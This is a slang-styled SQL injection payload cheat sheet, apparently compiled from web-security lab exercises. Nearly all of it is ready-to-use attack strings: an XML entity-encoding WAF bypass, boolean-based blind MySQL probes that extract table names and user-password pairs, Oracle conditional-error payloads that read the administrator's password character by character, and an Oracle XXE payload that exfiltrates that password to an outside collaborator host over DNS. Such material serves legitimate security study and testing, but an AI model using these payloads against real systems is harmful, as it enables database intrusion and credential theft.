# 🌶️ SQLi Payload Cheat Sheet: DBs Folded fr fr

A quick-reference cheat sheet of the exact SQL injection payloads, conditional statements, and XML bypasses I documented while solving these labs. Safe to use for quick reference during testing and learning!

---

## 1. 🛡️ Bypassing WAFs & Filters (WAF Caught Lacking)
When the WAF thinks it's safe because it blocks space or standard keywords:

### 🧩 HTML/XML Entity Encoding (XML Bypass)
*   **The Vibe:** When signature-based filters block `UNION` or `SELECT`.
*   **The Hack:** Hack Vector extension encoding inside XML parameters:
    ```xml
    <storeId><@html_entities>
    1 union select password from users
    </@html_entities></storeId>
    ```

---

## 2. 🦇 Blind SQL Injection (Inferential Rizz)
When the page is quiet but the database is leaking details:

### 📊 Boolean-Based Schema Mapping (MySQL)
*   **Table Count:**
    ```sql
    1' and (select count(table_name) from information_schema.tables where table_schema=database())>1#
    ```
*   **Table Substring Probing:**
    ```sql
    1' and substring((select table_name from information_schema.tables where table_schema=database() limit 0,1),1,1)='a'#
    ```
*   **Column Count:**
    ```sql
    1' and (select count(column_name) from information_schema.columns where table_schema=database() and table_name='users' limit 0,1)>'1'#
    ```
*   **Exfiltration Length Check:**
    ```sql
    1' and length((select group_concat(concat(user,0x2d,password)) from users))>200#
    ```
*   **Master Concatenated Character Exfiltration:**
    ```sql
    1' AND SUBSTRING((SELECT GROUP_CONCAT(concat(user,0x2d,password)) FROM users), 1, 1) = 'a' -- +
    ```

---

## 3. 💥 Error-Based Blind (Divide and Conquer)
When you have to break the backend to get the answers:

### 🛑 Oracle Divide-by-Zero Conditional Error
*   **The Hack:** Force a database error on `TRUE` conditions using a case statement and `1/0` division.
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
    ```
*   **Probing Char-by-Char:**
    ```sql
    UgKz1orRXPh9Tcs9'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
    ```

---

## 📡 4. Out-of-Band Exfiltration (DNS Rizz)
When the database is locked inside a separate thread and you have to force it to call home:

### 🦉 Oracle XXE DNS Trigger
*   **The Hack:** Combining dynamic string concatenation with Oracle's XML functions to trigger a DNS resolution containing the flag back to your host.
    ```sql
    x'+UNION+SELECT+EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">%remote;]>'),'/l')+FROM+dual--
    ```
